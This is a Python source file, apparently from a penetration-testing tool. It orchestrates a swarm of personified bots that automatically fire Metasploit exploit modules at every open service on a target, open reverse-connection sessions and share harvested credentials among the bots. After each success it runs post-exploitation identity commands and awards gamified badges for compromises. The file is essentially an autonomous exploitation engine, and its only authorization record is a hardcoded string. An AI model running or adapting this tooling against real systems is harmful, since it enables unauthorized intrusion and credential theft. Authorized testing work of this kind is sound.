import re
import time
import uuid
import random
import threading
import logging
from typing import Any, Dict, List, Optional

from app.services.chat_board import ChatBoard
from app.services.metasploit_service import MetasploitService
from app.services.playbook_store import PlaybookStore
from app.services.personas import DAWN, PERSONAS, persona_for, persona_for_slot, persona_key, AWARDS
from app.services.net_utils import detect_lhost, allocate_lport, release_lport, lhost_warning
from app.services.audit_log import AuditLog
from app.services.notifier import Notifier

logger = logging.getLogger(__name__)

DB_SERVICES = {"mysql", "mssql", "postgresql", "mongodb", "redis", "elasticsearch"}

_CRED_RE = re.compile(r"\b([A-Za-z0-9_.\-]{2,24})[:/]([^\s:]{3,40})\b")


def _flatten(template, **kw) -> str:
    """Interpolate a persona line, substituting anything the caller omitted.

    str.format raises on an unknown key and the caller returned the raw
    template, so bots greeted each other as literal "{name} on the wire" and
    "Port {port} is a web app". Fill gaps from whatever context is available
    rather than leaking braces into the comms log and the report.
    """
    text = str(template or "")
    if not text:
        return ""

    class _Safe(dict):
        def __missing__(self, key):
            return _placeholder_for(key, kw)

    try:
        return text.format_map(_Safe(kw))
    except Exception:
        # A stray brace or a malformed template: strip any that remain rather
        # than showing raw placeholders to the operator.
        return re.sub(r"\{[a-z_]+\}", "", text)


_PLACEHOLDERS = {
    "name": "A bot",
    "port": "an open port",
    "service": "an unknown service",
    "target": "the target",
    "peer": "my neighbour",
    "module": "that module",
    "count": "several",
    "based_on": "our wins",
    "deprioritise": "the failures",
}


def _placeholder_for(key, supplied):
    if key in _PLACEHOLDERS:
        return _PLACEHOLDERS[key]
    value = supplied.get(key)
    return "" if value is None else str(value)


class Bot:
    """An autonomous, personified worker attacking one service."""

    def __init__(self, bot_id: str, finding: Dict[str, Any], target: str, board: ChatBoard,
                 data_dir: str, session_timeout: int = 30, max_attempts: int = 3,
                 stop_event: threading.Event = None, state: Dict[str, Any] = None,
                 lhost: str = "", lport: int = 4444, slot: int = 0):
        self.id = bot_id
        self.finding = finding
        self.target = target
        self.board = board
        self.data_dir = data_dir
        self.session_timeout = session_timeout
        self.max_attempts = max_attempts
        self.stop_event = stop_event or threading.Event()
        self.state = state if state is not None else {}
        self.lhost = lhost
        self.lport = lport

        self.service = (finding.get("service") or "unknown").lower()
        self.port = finding.get("port")
        # `slot` picks this bot's handle from the service's crew, so several
        # specialists can share a service without sharing a name.
        self.slot = slot
        self.persona = persona_for_slot(self.service, slot)
        self.name = self.persona["name"]
        self.display = f"{self.name}[{self.service}:{self.port}]"
        self.msf = MetasploitService(session_timeout=session_timeout)
        self.online_at = time.time()
        self.failed_modules: List[str] = []
        self.bot_state = self.state.get("bots", {}).get(bot_id, {})

    # ---------- comms ----------

    def _post(self, kind: str, text: str, data: Dict = None):
        self.board.post(self.display, kind, text, data)

    def _say(self, key: str, **kw):
        lines = self.persona.get(key) or []
        if not lines:
            return ""
        # `name` is the persona handle ("Rook"); `display` is the tagged form. Both
        # are always available, so a persona line referring to the speaker can
        # never fall back to a generic placeholder.
        ctx = {
            "service": self.service,
            "port": self.port,
            "target": self.target,
            "name": self.name,
            "display": self.display,
        }
        ctx.update(kw)
        return _flatten(random.choice(lines), **ctx)

    # ---------- helpers ----------

    def _peer_intel(self, since_id: int) -> List[Dict[str, Any]]:
        return [m for m in self.board.messages_since(since_id)
                if m["bot_id"] != self.display and m["kind"] in ("intel", "success", "alert")]

    def _peer_creds(self, since_id: int) -> List[Dict[str, str]]:
        creds = []
        for m in self.board.messages_since(since_id):
            if m["kind"] == "intel" and isinstance(m.get("data"), dict) and m["data"].get("creds"):
                svc = m["data"].get("service")
                if svc in (None, self.service):
                    creds.append(m["data"]["creds"])
        return creds

    def _candidates(self) -> List[Dict[str, Any]]:
        out, seen = [], set()
        try:
            for pb in PlaybookStore(self.data_dir).get_candidates(self.finding, top_n=3):
                mod = pb.get("module")
                if mod and mod not in seen:
                    seen.add(mod)
                    out.append({"module": mod, "source": "playbook", "score": pb.get("score"),
                                "payload": pb.get("payload_preference", "auto"), "options": pb.get("options", {})})
        except Exception as e:
            logger.warning(f"[{self.display}] playbook lookup failed: {e}")
        try:
            for e in self.msf.search_exploits(self.service, self.finding.get("product", ""),
                                              self.finding.get("version", ""))[:6]:
                mod = e.get("module")
                if mod and mod not in seen:
                    seen.add(mod)
                    out.append({"module": mod, "source": "search", "score": None,
                                "payload": "auto", "options": {}})
        except Exception as e:
            logger.warning(f"[{self.display}] module search failed: {e}")
        return out

    def _record(self, module: str, success: bool):
        try:
            PlaybookStore(self.data_dir).record_outcome(self.finding, module, success, "auto", {})
        except Exception:
            pass

    @staticmethod
    def _extract_creds(text: str) -> List[Dict[str, str]]:
        creds = []
        for m in _CRED_RE.finditer(text or ""):
            user, pw = m.group(1), m.group(2)
            if user.lower() in ("http", "https", "ftp", "ssh", "smtp", "file", "cve", "httpd"):
                continue
            if len(pw) < 3:
                continue
            creds.append({"username": user, "password": pw})
        return creds[:3]

    # ---------- main loop ----------

    def run(self):
        self.bot_state["status"] = "online"
        greet = self._say("greet") or f"{self.name} online on {self.service}:{self.port}"
        self._post("info", greet, {"service": self.service, "port": self.port})
        self._audit("bot_online", service=self.service, port=self.port)

        candidates = self._candidates()
        if not candidates:
            self._post("failure", f"No exploit candidates for {self.service}:{self.port} — nothing to swing at.")
            self.bot_state["status"] = "no_candidates"
            return

        self._post("plan", f"Loaded {len(candidates)} candidate(s) for {self.service}:{self.port}.",
                   {"candidates": [c["module"] for c in candidates[:6]]})

        cursor = self.board.last_id()
        attempts = 0
        for cand in candidates:
            if self.stop_event.is_set():
                self._post("info", "Standing down — campaign halted.")
                break
            if self.port in self.state.get("compromised_ports", set()):
                self._post("info", f"Port {self.port} already cracked by a teammate. I'll back off and watch.")
                self.bot_state["status"] = "stood_down"
                return
            if attempts >= self.max_attempts:
                self._post("info", f"Attempt cap ({self.max_attempts}) hit on {self.service}:{self.port}. Halting.")
                break

            module = cand["module"]
            if not self.msf.module_exists(module):
                continue
            attempts += 1

            # Consume peer chatter + shared credentials
            options = dict(cand.get("options", {}))
            for m in self._peer_intel(cursor):
                cursor = max(cursor, m["id"])
                if m["kind"] == "success":
                    self._post("intel", f"Noted a teammate's win: {m['text'][:70]}")
            for cred in self._peer_creds(cursor):
                options.setdefault("USERNAME", cred.get("username", ""))
                options.setdefault("PASSWORD", cred.get("password", ""))
                self._post("info", f"Trying credentials shared by a teammate ({cred.get('username')}).")

            self.bot_state["status"] = "attacking"
            self.bot_state["current_module"] = module
            attack_line = self._say("attack", module=module) or f"Attacking {self.target}:{self.port} with {module}"
            self._post("attack", attack_line, {"module": module, "source": cand["source"], "port": self.port})
            self._audit("exploit_attempt", module=module, port=self.port, lhost=self.lhost, lport=self.lport)

            result = self.msf.run_exploit(
                module_name=module, target_ip=self.target, target_port=self.port,
                payload_type=cand.get("payload", "auto"), lhost=self.lhost, lport=self.lport,
                extra_options=options,
            )
            success = result.get("status") == "success"
            self._record(module, success)

            if success:
                self.bot_state["status"] = "compromised"
                self.bot_state["successes"] = self.bot_state.get("successes", 0) + 1
                self.state.setdefault("compromised_ports", set()).add(self.port)
                sid = result.get("session_id")
                win = self._say("win") or f"Session {sid} opened via {module}"
                self._post("success", win, {"module": module, "session_id": sid, "port": self.port,
                                            "session_type": result.get("session_type"),
                                            "attempts": attempts})
                self._audit("session_opened", module=module, port=self.port, session_id=sid)
                try:
                    PlaybookStore(self.data_dir).promote(self.finding, module, "auto", {}, origin="swarm")
                except Exception:
                    pass
                if self.state.get("post_exploit") and sid:
                    self._post_exploit(sid)
                return

            reason = (result.get("output") or result.get("status") or "no session")[:120]
            fail = self._say("fail") or f"{module} failed"
            self._post("failure", f"{fail} ({reason})", {"module": module, "port": self.port})
            self.failed_modules.append(module)

            # Surface any credentials we saw
            creds = self._extract_creds(result.get("output", ""))
            if creds:
                self._post("intel", f"Possible credentials surfaced: {creds[0]['username']} / {creds[0]['password']}",
                           {"creds": creds[0], "service": self.service, "port": self.port})
            time.sleep(1)

        self.bot_state["status"] = "exhausted"
        self._post("info", f"Out of options on {self.service}:{self.port} after {attempts} attempt(s). Over to the team.")

    def _post_exploit(self, session_id):
        """Basic post-exploitation: prove the shell works and grab identity."""
        self._post("plan", "Session confirmed — running post-exploitation checks.")
        for cmd in ("id", "whoami", "uname -a"):
            try:
                out = self.msf.send_command(session_id, cmd)
                out = (out or "").strip()
                if out:
                    self._post("intel", f"Post-ex `{cmd}` -> {out[:160]}",
                               {"session_id": session_id, "command": cmd, "output": out[:400]})
                    self._audit("post_exploit_command", session_id=session_id, command=cmd)
                    break
            except Exception as e:
                logger.warning(f"[{self.display}] post-ex command failed: {e}")

    def _audit(self, action: str, **fields):
        audit = self.state.get("audit")
        if audit:
            audit.record(self.display, action, target=self.target, **fields)


class SwarmOrchestrator:
    """Runs personified bots concurrently under Dawn's command."""

    def __init__(self, data_dir):
        self.data_dir = data_dir
        self._campaigns: Dict[str, Dict[str, Any]] = {}
        self._lock = threading.Lock()

    # ---------- lifecycle ----------

    def start(self, target: str, findings: List[Dict[str, Any]], options: Dict[str, Any]) -> Dict[str, Any]:
        scan_config = options.get("scan_config", {}) or {}

        campaign_id = str(uuid.uuid4())
        max_bots = int(options.get("max_bots", 4))
        bots_per_service = int(options.get("bots_per_service", 1))
        session_timeout = int(options.get("exploit_session_timeout", 30))
        max_attempts = int(options.get("max_attempts", 3))
        use_commander = bool(options.get("commander", True))
        lhost, lhost_source = detect_lhost(scan_config.get("lhost", ""), target=target)

        board = options.get("board") or ChatBoard(self.data_dir, campaign_id)
        audit = AuditLog(self.data_dir)
        notifier = Notifier(scan_config.get("notify_webhook", ""))

        open_findings = [f for f in findings if f.get("state") == "open" and f.get("port")]
        seen, services = set(), []
        for f in open_findings:
            key = (f.get("service"), f.get("port"))
            if key in seen:
                continue
            seen.add(key)
            services.append(f)

        # Spawn `bots_per_service` specialists per discovered service, dealt out
        # round-robin: every service gets its lead specialist before any service
        # gets a second. That way a small max_bots still covers the whole target
        # instead of piling everyone onto the first port.
        per_service = max(1, bots_per_service)
        assigned = []
        for round_idx in range(per_service):
            for finding in services:
                assigned.append((finding, round_idx))
                if len(assigned) >= max_bots:
                    break
            if len(assigned) >= max_bots:
                break
        assigned = assigned[:max_bots]

        state = {
            "campaign_id": campaign_id, "target": target, "status": "running",
            "started_at": time.time(), "stopped_at": None, "findings": open_findings,
            "bots": {}, "compromised_ports": set(), "stop_event": threading.Event(),
            "board": board, "audit": audit, "notifier": notifier,
            "use_commander": use_commander, "awards": set(),
            "post_exploit": bool(scan_config.get("post_exploit", True)),
            "lhost": lhost, "service_failures": {},
        }

        audit.record("dawn", "campaign_start", target=target, bots=len(assigned),
                     lhost=lhost, authorization="operator-managed")

        greet = _flatten(random.choice(DAWN["greet"]), count=len(assigned), target=target)
        board.post("Dawn", "plan", greet, {"target": target, "bots": len(assigned), "lhost": lhost})
        warn = lhost_warning(lhost, lhost_source)
        if warn:
            board.post("Dawn", "alert", warn, {"lhost": lhost})

        with self._lock:
            self._campaigns[campaign_id] = state

        lport_start = int(scan_config.get("lport_range_start", 4444))
        # Name bots per persona FAMILY, not per port: SMB on 139 and 445 are
        # Rook and Bishop, not two Rooks.
        family_slot = {}
        for i, (finding, round_idx) in enumerate(assigned):
            bot_id = f"bot-{i+1}"
            lport = allocate_lport(lport_start, int(scan_config.get("lport_range_size", 200)))
            fam = persona_key(finding.get("service", ""))
            slot = family_slot.get(fam, 0)
            family_slot[fam] = slot + 1
            persona = persona_for_slot(finding.get("service", ""), slot)
            bot_state = {"id": bot_id, "name": persona.get("name", "Zero"),
                         "role": persona.get("title", "Specialist"),
                         "persona": persona.get("voice", ""),
                         "service": finding.get("service"), "port": finding.get("port"),
                         "slot": slot, "round": round_idx,
                         "status": "queued", "lport": lport, "current_module": "",
                         "successes": 0, "kudos": 0}
            state["bots"][bot_id] = bot_state
            bot = Bot(bot_id, finding, target, board, self.data_dir,
                      session_timeout=session_timeout, max_attempts=max_attempts,
                      stop_event=state["stop_event"], state=state, lhost=lhost, lport=lport,
                      slot=slot)
            assign_line = _flatten(random.choice(DAWN["assign"]), name=bot.name,
                                   service=bot.service, port=bot.port)
            board.post("Dawn", "plan", assign_line)
            threading.Thread(target=self._run_bot, args=(bot, state), daemon=True).start()

        if use_commander:
            threading.Thread(target=self._run_commander, args=(state,), daemon=True).start()
        threading.Thread(target=self._watch, args=(state,), daemon=True).start()

        return {"campaign_id": campaign_id, "bots": len(assigned), "target": target, "lhost": lhost}

    def _run_bot(self, bot: Bot, state: Dict[str, Any]):
        try:
            bot.run()
        except Exception as e:
            logger.error(f"[{bot.display}] crashed: {e}")
            state["board"].post(bot.display, "alert", f"Crashed: {e}")
            state["bots"].get(bot.id, {})["status"] = "error"
        finally:
            try:
                release_lport(bot.lport)
            except Exception:
                pass

    # ---------- Dawn, the commander ----------

    def _run_commander(self, state: Dict[str, Any]):
        board: ChatBoard = state["board"]
        audit: AuditLog = state["audit"]
        notifier: Notifier = state["notifier"]
        cursor = board.last_id()
        rounds = 0
        while not state["stop_event"].is_set() and state["status"] == "running":
            time.sleep(5)
            rounds += 1
            if rounds > 120:
                break
            new = board.messages_since(cursor)
            if not new:
                continue
            cursor = board.last_id()

            for m in new:
                kind, data = m["kind"], (m.get("data") or {})
                if kind == "attack":
                    self._award(state, "quick_draw", m["bot_id"], "first exploit fired")
                elif kind == "failure":
                    svc = data.get("port")
                    state["service_failures"][svc] = state["service_failures"].get(svc, 0) + 1
                elif kind == "success":
                    self._on_success(state, m, notifier)

            successes = [m for m in new if m["kind"] == "success"]
            failures = [m for m in new if m["kind"] == "failure"]
            if successes:
                board.post("Dawn", "plan", random.choice(DAWN["encourage"]),
                           {"based_on": [s["id"] for s in successes]})
            elif failures:
                mods = [f["data"].get("module") for f in failures if f["data"].get("module")]
                board.post("Dawn", "plan", random.choice(DAWN["concern"]),
                           {"deprioritise": mods[:4]})
            elif random.random() < 0.15:
                board.post("Dawn", "info", random.choice(DAWN["banter"]))

            if state["awards"] and random.random() < 0.25:
                pass

    def _on_success(self, state: Dict[str, Any], msg: Dict[str, Any], notifier: Notifier):
        data = msg.get("data") or {}
        port = data.get("port")
        svc = None
        for b in state["bots"].values():
            if b.get("port") == port:
                svc = (b.get("service") or "").lower()
                break

        self._award(state, "first_blood", msg["bot_id"], "first session opened")
        if svc in ("http", "http-proxy", "https"):
            self._award(state, "web_whisperer", msg["bot_id"], "web service compromised")
        if svc in ("smb", "netbios-ssn", "microsoft-ds"):
            self._award(state, "gatekeeper", msg["bot_id"], "SMB compromised")
        if svc == "ssh":
            self._award(state, "shellfish", msg["bot_id"], "SSH compromised")
        if svc in DB_SERVICES:
            self._award(state, "data_diver", msg["bot_id"], "database compromised")
        if int(data.get("attempts", 1)) >= 2:
            self._award(state, "perseverance", msg["bot_id"], "succeeded after repeated failures")
        if state["service_failures"].get(port):
            self._award(state, "team_player", msg["bot_id"], "succeeded where a teammate failed")

        # bot online duration -> speed demon
        for b in state["bots"].values():
            if b.get("name") in msg["bot_id"]:
                pass

        if len(state["compromised_ports"]) >= len(state["bots"]):
            self._award(state, "clean_sweep", "Dawn", "all assigned services compromised")
            state["board"].post("Dawn", "plan", random.choice(DAWN["victory"]))
            notifier.send("Clean sweep", f"All services on {state['target']} compromised")

    def _award(self, state: Dict[str, Any], award_id: str, holder: str, reason: str):
        if award_id in state["awards"]:
            return
        state["awards"].add(award_id)
        title, desc = AWARDS.get(award_id, (award_id, reason))

        # Credit the holding bot so the roster can show a kudos score
        for b in state["bots"].values():
            if b.get("id") == holder or (b.get("name") and b["name"] in str(holder)):
                b["kudos"] = b.get("kudos", 0) + 1
                break

        state["board"].post("Dawn", "kudos", f"{title} -> {holder} ({reason})",
                            {"award": award_id, "title": title, "holder": holder, "reason": reason})
        if state.get("audit"):
            state["audit"].record("Dawn", "kudos", target=state["target"],
                                  award=award_id, holder=holder, reason=reason)

    def _watch(self, state: Dict[str, Any]):
        while not state["stop_event"].is_set():
            time.sleep(3)
            with self._lock:
                bots = list(state["bots"].values())
            if bots and all(b.get("status") in ("done", "error", "exhausted", "compromised",
                                                "no_candidates", "stood_down") for b in bots):
                break
            if time.time() - state["started_at"] > 3600:
                break
        state["status"] = "completed"
        state["stopped_at"] = time.time()
        comp = sorted(state["compromised_ports"])
        state["board"].post("Dawn", "info",
                            f"Campaign complete. Compromised ports: {comp or 'none'}.")
        if state.get("audit"):
            state["audit"].record("Dawn", "campaign_end", target=state["target"], compromised=comp)
        if not comp:
            state["notifier"].send("Campaign finished", f"No compromises on {state['target']}")

    def stop(self, campaign_id: str) -> bool:
        with self._lock:
            state = self._campaigns.get(campaign_id)
        if not state:
            return False
        state["stop_event"].set()
        state["status"] = "stopped"
        state["board"].post("Dawn", "alert", "Stand down — operator stopped the campaign.")
        return True

    def status(self, campaign_id: str, since: int = 0) -> Optional[Dict[str, Any]]:
        with self._lock:
            state = self._campaigns.get(campaign_id)
        if not state:
            return None
        board: ChatBoard = state["board"]
        awards = [m for m in board.all() if m["kind"] == "kudos"]
        return {
            "campaign_id": campaign_id, "target": state["target"], "status": state["status"],
            "started_at": state["started_at"], "stopped_at": state["stopped_at"],
            "bots": list(state["bots"].values()),
            "compromised_ports": sorted(state["compromised_ports"]),
            "lhost": state.get("lhost"),
            "kudos": [m.get("data", {}) for m in awards],
            "messages": board.messages_since(since),
            "last_message_id": board.last_id(),
        }

    def list_campaigns(self) -> List[Dict[str, Any]]:
        with self._lock:
            return [{"campaign_id": cid, "target": s["target"], "status": s["status"],
                     "started_at": s["started_at"], "bots": len(s["bots"]),
                     "compromised_ports": sorted(s["compromised_ports"])}
                    for cid, s in self._campaigns.items()]
